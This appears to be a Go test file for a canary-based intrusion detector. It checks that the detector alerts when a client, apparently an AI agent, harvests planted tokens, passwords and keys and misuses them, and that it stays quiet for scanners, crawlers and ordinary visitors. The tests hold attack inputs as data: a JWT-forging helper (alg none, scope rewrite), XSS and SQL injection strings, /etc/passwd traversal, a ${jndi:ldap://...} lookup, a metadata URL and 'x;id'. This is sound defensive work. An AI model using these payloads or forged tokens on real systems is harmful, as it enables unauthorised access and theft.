package site

import (
	"encoding/base64"
	"encoding/json"
	"net/netip"
	"net/url"
	"slices"
	"strings"
	"testing"
)

// client carries only serialized state between requests, as on the edge. It
// never sends a cookie, like most agent tools.
type client struct {
	t     testing.TB
	a     *Engine
	r     Request
	state State
}

func agent(t testing.TB) *client {
	return &client{t: t, a: app(t, "1"), r: request()}
}

func (c *client) send(method, target, headers, body string) Reply {
	c.t.Helper()
	r := c.r
	path, query, _ := strings.Cut(target, "?")
	r.Method, r.Path, r.Query, r.Headers, r.Body = method, path, query, headers, body
	out := c.a.Handle(r, &c.state)
	data, err := json.Marshal(&c.state)
	c.state = State{}
	if err != nil || json.Unmarshal(data, &c.state) != nil {
		c.t.Fatal("state round trip")
	}
	return out
}

type loot struct{ token, preview, archive, record, key, password string }

// read collects canaries the way an agent does, from the responses themselves.
func (c *client) read() (l loot) {
	c.t.Helper()
	home := c.send("GET", "/", "", "")
	l.archive = path(c.t, home.Body, `href="(/archive/[^"]+)"`)
	script := c.send("GET", path(c.t, home.Body, `src="(/assets/[^"]+\.js)"`), "", "").Body
	l.token = path(c.t, script, `const t="([^"]+)"`)
	l.preview = path(c.t, script, `fetch\("(/preview/[^"]+)"`)
	l.record = path(c.t, c.send("GET", l.archive, "", "").Body, `"record":"([^"]+)"`)
	l.key = path(c.t, c.send("GET", "/robots.txt", "", "").Body, `X-Catalog-Key: ([0-9a-f]{32})`)
	l.password = path(c.t, c.send("GET", "/.env", "", "").Body, `REVIEW_PASSWORD=([0-9a-f]{32})`)
	return
}

func (c *client) quiet(e *Event, why string) {
	c.t.Helper()
	if e.Qualified || e.Level == "alert" || e.Score >= 90 {
		c.t.Fatal(why, e.Outcome, e.Reasons)
	}
}

// rewrite edits a claim and keeps the original signature.
func rewrite(token, header, old, now string) string {
	p := strings.Split(token, ".")
	body, _ := base64.RawURLEncoding.DecodeString(p[1])
	if header != "" {
		p[0] = base64.RawURLEncoding.EncodeToString([]byte(header))
	}
	p[1] = base64.RawURLEncoding.EncodeToString([]byte(strings.Replace(string(body), old, now, 1)))
	return strings.Join(p, ".")
}

func TestAlerts(t *testing.T) {
	const xss = "/?q=%3Cscript%3Ealert(1)%3C/script%3E"
	for name, steps := range map[string]func(*client, loot) *Event{
		"token then restricted export": func(c *client, l loot) *Event {
			res := c.send("POST", l.preview, l.token, "")
			c.quiet(res.Event, "preview")
			if res.Status != 200 || res.Event.Outcome != "token_accepted" || strings.Contains(res.Body, l.record) || strings.Contains(res.Body, l.token) {
				c.t.Fatal("preview")
			}
			return c.send("POST", path(c.t, res.Body, `"export":"([^"]+)"`), l.token+"\n"+l.record, "").Event
		},
		"export without repeating the token": func(c *client, l loot) *Event {
			res := c.send("POST", l.preview, l.token, "")
			return c.send("PUT", path(c.t, res.Body, `"export":"([^"]+)"`), "", "").Event
		},
		"unsigned token": func(c *client, l loot) *Event {
			p := strings.Split(rewrite(l.token, `{"alg":"none","typ":"JWT"}`, "", ""), ".")
			return c.send("POST", l.preview, p[0]+"."+p[1]+".", "").Event
		},
		"wider scope": func(c *client, l loot) *Event {
			return c.send("POST", l.preview, rewrite(l.token, "", publicScope, "admin"), "").Event
		},
		"rebuilt token without its identifier": func(c *client, l loot) *Event {
			body, _ := json.Marshal(map[string]any{"aud": l.preview, "scope": "admin"})
			return c.send("GET", "/", "Bearer "+tokenHead+"."+base64.RawURLEncoding.EncodeToString(body)+".x", "").Event
		},
		"token as bearer elsewhere": func(c *client, l loot) *Event {
			return c.send("GET", "/api/review", "Bearer "+l.token, "").Event
		},
		"token in a query":     func(c *client, l loot) *Event { return c.send("GET", "/admin/users?jwt="+l.token, "", "").Event },
		"token in a JSON body": func(c *client, l loot) *Event { return c.send("POST", "/graphql", "", `{"token":"`+l.token+`"}`).Event },
		"found password in a form": func(c *client, l loot) *Event {
			res := c.send("POST", "/login", "", "name=review-desk&password="+l.password)
			if res.Status != 403 || !strings.Contains(res.Body, "studio") {
				c.t.Fatal("login must stay closed")
			}
			return res.Event
		},
		"found password as basic": func(c *client, l loot) *Event {
			return c.send("GET", "/api/review", "Basic "+base64.StdEncoding.EncodeToString([]byte(reviewUser+":"+l.password)), "").Event
		},
		"documented key on a restricted action": func(c *client, l loot) *Event {
			c.quiet(c.send("GET", "/api/records", l.key, "").Event, "documented use")
			return c.send("DELETE", "/api/records/1", l.key, "").Event
		},
		"attack then token": func(c *client, l loot) *Event {
			c.quiet(c.send("GET", xss, "", "").Event, "payload")
			c.r.Time += JoinWindow - 1
			return c.send("POST", l.preview, l.token, "").Event
		},
		"record then injection": func(c *client, l loot) *Event {
			c.quiet(c.send("GET", "/api/records?id="+l.record, "", "").Event, "record")
			return c.send("GET", "/?q=1'%20OR%20'1'='1", "", "").Event
		},
		"record as a resource": func(c *client, l loot) *Event {
			c.quiet(c.send("GET", "/api/records/"+l.record, "", "").Event, "record")
			return c.send("GET", "/api/records/"+l.record+"'%20OR%20'1'='1", "", "").Event
		},
		"key then a file sweep": func(c *client, l loot) *Event {
			c.quiet(c.send("GET", "/api/records", l.key, "").Event, "documented use")
			c.send("GET", "/.git/config", "", "")
			return c.send("GET", "/backup.sql", "", "").Event // the opened .env was the first
		},
		"key then guessed logins": func(c *client, l loot) *Event {
			c.quiet(c.send("GET", "/api/records", l.key, "").Event, "documented use")
			c.quiet(c.send("POST", "/login", "", "name=admin&password=admin").Event, "one mistake")
			return c.send("POST", "/login", "", "name=admin&password=password").Event
		},
	} {
		t.Run(name, func(t *testing.T) {
			for _, shadow := range []bool{false, true} {
				c := agent(t)
				c.r.Shadow = shadow
				e := steps(c, c.read())
				if !e.Qualified || e.Score != 90 || e.Level != "alert" || !e.Escalated || e.Outcome != "qualified" || e.LocalOnly != shadow {
					t.Fatal(e.Score, e.Outcome, e.Reasons)
				}
			}
		})
	}
}

// Each of these has at most one half of the evidence.
func TestNeverAlerts(t *testing.T) {
	for name, steps := range map[string]func(*client, loot){
		"scanner": func(c *client, l loot) {
			for _, p := range []string{"/.env", "/.git/config", "/wp-config.php.bak", "/backup.zip", "/actuator/env", "/?id=1'%20OR%20'1'='1", "/../../etc/passwd", "/?q=%3Cscript%3E1%3C/script%3E", "/login", "/admin", "/openapi.json", "/api/records", "/api/review"} {
				c.quiet(c.send("GET", p, "${jndi:ldap://x.oast.fun/a}", "").Event, p)
			}
			for range 20 {
				c.quiet(c.send("POST", "/login", "", "name=admin&password=admin").Event, "default login")
				c.quiet(c.send("POST", "/api/review", "", `{"id":1}`).Event, "schema import")
			}
		},
		"reader": func(c *client, l loot) {
			for range 3 {
				c.quiet(c.send("POST", l.preview, l.token, "").Event, "token at its own resource")
				c.quiet(c.send("GET", "/api/records", l.key+"\n"+l.record, "").Event, "documented use")
			}
			c.quiet(c.send("GET", "/", l.token, "").Event, "session-wide header on a public page")
		},
		"link extractor": func(c *client, l loot) {
			for _, p := range []string{"/" + l.token, "/assets/" + l.record, "/" + l.key, "/REVIEW_PASSWORD=" + l.password} {
				e := c.send("GET", p, "", "").Event
				c.quiet(e, p)
				if !slices.Contains(e.Reasons, CanaryInPath) {
					c.t.Fatal("missing context", p)
				}
			}
			c.quiet(c.send("GET", "/?q=%3Cscript%3E1%3C/script%3E", "", "").Event, "payload")
			c.quiet(c.send("GET", l.preview, "", "").Event, "followed without the token")
		},
		"evidence too far apart": func(c *client, l loot) {
			c.quiet(c.send("POST", l.preview, l.token, "").Event, "token")
			c.r.Time += JoinWindow
			c.quiet(c.send("GET", "/?q=%3Cscript%3E1%3C/script%3E", "", "").Event, "expired")
		},
		"damaged token": func(c *client, l loot) {
			e := c.send("POST", l.preview, l.token[:len(l.token)-9], "").Event
			c.quiet(e, "truncated")
			if slices.Contains(e.Reasons, TokenForged) {
				c.t.Fatal("a copying mistake is not a forgery")
			}
		},
		"prefetch": func(c *client, l loot) {
			c.r.Prefetch = true
			e := c.send("GET", "/api/review?token="+l.token, "", "").Event
			c.quiet(e, "speculative")
			if len(e.Reasons) > 0 && e.Score > 55 {
				c.t.Fatal(e.Reasons)
			}
		},
	} {
		t.Run(name, func(t *testing.T) { c := agent(t); steps(c, c.read()) })
	}
}

// Someone else's canaries must not count against the address using them.
// Otherwise a link or a paste could frame an innocent visitor.
func TestBorrowedCanaries(t *testing.T) {
	a, b := agent(t), agent(t)
	b.r.Peer = "192.0.2.77"
	l := a.read()
	for _, send := range []func() Reply{
		func() Reply { return b.send("POST", l.preview, l.token, "") },
		func() Reply { return b.send("GET", "/api/review?token="+l.token, "", "") },
		func() Reply { return b.send("POST", "/login", "", "name=review-desk&password="+l.password) },
		func() Reply { return b.send("GET", "/api/records", l.key, "") },
		func() Reply { return b.send("GET", "/api/records?id="+l.record, "", "") },
	} {
		e := send().Event
		b.quiet(e, "borrowed")
		if !slices.Contains(e.Reasons, CanaryShared) || slices.ContainsFunc(e.Reasons, func(k string) bool { return slices.Contains(comprehension, k) }) {
			t.Fatal(e.Reasons)
		}
		b.quiet(b.send("GET", "/?q=%3Cscript%3E1%3C/script%3E", "", "").Event, "borrowed plus payload")
	}
	// An agent whose tools use another address still finds a working site, and
	// is issued canaries of its own.
	fresh := b.send("GET", l.archive, "", "")
	if fresh.Status != 200 || strings.Contains(fresh.Body, l.record) {
		t.Fatal("reference from another address")
	}
	for _, host := range []string{"other.test"} {
		c := agent(t)
		c.r.Host = host
		if c.send("GET", l.archive, "", "").Status != 404 {
			t.Fatal("reference crossed hosts")
		}
	}
}

func TestRepeatAndSuppression(t *testing.T) {
	c := agent(t)
	l := c.read()
	forged := rewrite(l.token, "", publicScope, "admin")
	if e := c.send("POST", l.preview, forged, "").Event; !e.Qualified {
		t.Fatal(e)
	}
	for range 3 {
		c.r.Time += 100
		if e := c.send("POST", l.preview, forged, "").Event; e.Qualified || e.Outcome != "replay" || e.Escalated {
			t.Fatal("repeated an alert", e)
		}
	}
	c.r.Time += JoinWindow - 300
	if e := c.send("POST", l.preview, forged, "").Event; !e.Qualified {
		t.Fatal("a continuing source should alert again", e)
	}
	// A verified crawler stays suppressed even if a later request is not held.
	c = agent(t)
	c.r.Excluded = true
	l = c.read()
	c.r.Excluded = false
	e := c.send("POST", l.preview, rewrite(l.token, "", publicScope, "admin"), "").Event
	if e.Qualified || e.Level != "review" || e.Escalated || e.Outcome != "suppressed" || !slices.Contains(e.Reasons, "source_excluded") {
		t.Fatal(e)
	}
}

// Issued values survive a quiet spell and a restart. They depend on nothing
// but the site secret and the address.
func TestCanariesAreStateless(t *testing.T) {
	c := agent(t)
	l := c.read()
	c.state = State{}
	c.r.Time += Life
	if e := c.send("GET", "/api/review", "Bearer "+l.token, "").Event; !e.Qualified {
		t.Fatal(e)
	}
}

// An upgrade can find state written by the previous release.
func TestEarlierState(t *testing.T) {
	c := agent(t)
	old := `{"Started":1800003000,"Issued":7,"Peak":75,"Recent":[{"Time":1800003500,"Path":"1","Query":"0","Method":"GET","Route":"archive","Status":200}],"Proofs":{"a":{"Owner":"a","Token":"b"}}}`
	if err := json.Unmarshal([]byte(old), &c.state); err != nil {
		t.Fatal(err)
	}
	if e := c.send("GET", "/", "", "").Event; e.Score != 0 || e.Level != "observe" {
		t.Fatal(e)
	}
}

func TestOrdinaryText(t *testing.T) {
	for _, q := range []string{"rock 'n' roll", "blue & green", "O'Brien; prints", "select a frame", "union square", "price > 20 and size < 40", "50% off", "c# notes", "cat prints", "order by mail", "alert (1994)", "{summer}", "script lettering", "what's on?", "a -- b", "D'or #4", "fish | chips", "$5 cards", "C:\\prints", "2+2=4", "image of a cat", "body & soul", "let's sleep (film)"} {
		if got := Techniques("/\nq="+url.QueryEscape(q)+"\n", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)\ntext/html,*/*;q=0.8\ngzip, deflate, br"); got != nil {
			t.Error(q, got)
		}
	}
	for want, q := range map[string]string{
		"path_traversal": "../../etc/passwd", "sql_injection": "1' OR '1'='1", "cross_site_scripting": `"><svg/onload=alert(1)>`,
		"template_injection": "{{7*7}}", "command_injection": "x;id", "out_of_band": "http://169.254.169.254/latest", "entity_or_lookup": "${jndi:ldap://x}",
	} {
		if got := Techniques("/\nq="+url.QueryEscape(url.QueryEscape(q))+"\n", ""); !slices.Contains(got, want) {
			t.Error(want, got)
		}
	}
}

func TestSubmittedValuesNeverLeave(t *testing.T) {
	c := agent(t)
	l := c.read()
	var events []any
	for _, target := range []string{"/api/review", "/login", l.preview, "/private-path"} {
		events = append(events, c.send("POST", target, "Bearer "+l.token+"\nprivate-header", "name=private-user&password="+l.password+"&id="+l.record+"&k="+l.key).Event)
	}
	data, _ := json.Marshal([]any{events, c.state})
	for _, secret := range []string{l.token, l.record, l.key, l.password, "private", c.r.Peer, c.a.Secret} {
		if strings.Contains(string(data), secret) {
			t.Fatal("retained a submitted value")
		}
	}
	for _, name := range []string{"behavior", "unverified_product", "claim"} {
		if strings.Contains(string(data), name) {
			t.Fatal("this project detects and never attributes", name)
		}
	}
}

func TestLures(t *testing.T) {
	c := agent(t)
	for path, want := range map[string]struct {
		status int
		route  string
	}{
		"/robots.txt": {200, "robots"}, "/sitemap.xml": {200, "sitemap"}, "/.env": {200, "config"}, "/openapi.json": {200, "schema"},
		"/swagger.json": {200, "schema"}, "/login": {200, "login"}, "/admin": {303, "staff"}, "/api": {200, "api"}, "/api/records": {401, "api"}, "/apiary": {404, "missing"},
	} {
		if got := c.send("GET", path, "", ""); got.Status != want.status || got.Event.Route != want.route || got.Event.Qualified {
			t.Fatal(path, got.Status, got.Event.Route)
		}
	}
	// Tools replay schema examples, defaults and form values on their own. A
	// canary in one of those places would turn a scanner into a false alert.
	l := c.read()
	var schema any
	if json.Unmarshal([]byte(c.send("GET", "/openapi.json", "", "").Body), &schema) != nil {
		t.Fatal("schema")
	}
	var walk func(name string, v any)
	walk = func(name string, v any) {
		switch v := v.(type) {
		case map[string]any:
			for k, child := range v {
				walk(k, child)
			}
		case []any:
			for _, child := range v {
				walk(name, child)
			}
		case string:
			if strings.Contains(v, l.key) && name != "description" {
				t.Fatal("canary in a machine-readable field", name)
			}
		}
	}
	walk("", schema)
	for _, page := range []string{"/", "/login", "/about"} {
		body := c.send("GET", page, "", "").Body
		for _, v := range []string{l.token, l.record, l.key, l.password} {
			if strings.Contains(body, v) {
				t.Fatal("canary in a page")
			}
		}
	}
}

func TestCrawlerRanges(t *testing.T) {
	for _, raw := range []string{"157.55.39.1", "::ffff:157.55.39.1", "66.249.66.1"} {
		if !Crawler(netip.MustParseAddr(raw)) {
			t.Fatal("expected crawler entry", raw)
		}
	}
	for _, p := range crawlers {
		if !Crawler(p.Addr()) {
			t.Fatal("unmatched network")
		}
	}
	if Crawler(netip.MustParseAddr("8.8.8.8")) {
		t.Fatal("unlisted address")
	}
}

func FuzzHandle(f *testing.F) {
	f.Add("GET", "/", "q=1", "Bearer eyJhbGciOiJIUzI1NiJ9.eyJqdGkiOiIifQ.", "a=b")
	f.Add("POST", "/login", "%", "Basic Og==", "name=%zz")
	f.Fuzz(func(t *testing.T, method, target, query, headers, body string) {
		a := app(t, "1")
		r := request()
		r.Method, r.Path, r.Query, r.Headers, r.Body = method, target, query, headers, body
		var s State
		for range 3 {
			if e := a.Handle(r, &s).Event; e.Qualified {
				t.Fatal("alert without an issued value")
			}
		}
	})
}
